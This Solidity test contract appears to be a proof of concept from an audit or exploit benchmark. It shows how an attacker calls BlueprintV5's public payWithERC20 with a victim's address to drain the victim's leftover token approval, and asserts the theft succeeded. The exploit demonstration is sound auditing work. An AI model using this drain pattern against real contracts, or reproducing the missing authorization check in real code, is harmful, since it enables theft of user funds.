// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_260_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        // Owner enables mockToken as payment token and sets create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim approves BlueprintV5 (normal setup, but more than the 100e18 cost)
        address victim = address(0xBEEF);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Register participants for impact measurement before funds move
        _victim(victim);
        _attacker(address(0xA77AC4));
        _protocol(address(blueprint));

        // Victim creates an agent (cost 100e18 deducted to fee wallet)
        bytes32 pid = keccak256("victim-project");
        vm.prank(victim);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "https://server", address(mockToken));

        // Attack: attacker calls public payWithERC20 with victim as fromAddress
        address attacker = address(0xA77AC4);
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 900e18, victim, attacker);

        // Assert harmful outcome
        assertEq(mockToken.balanceOf(attacker), 900e18, "attacker did not gain");
        assertEq(mockToken.balanceOf(victim), 0, "victim did not lose");

        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);
    }
}
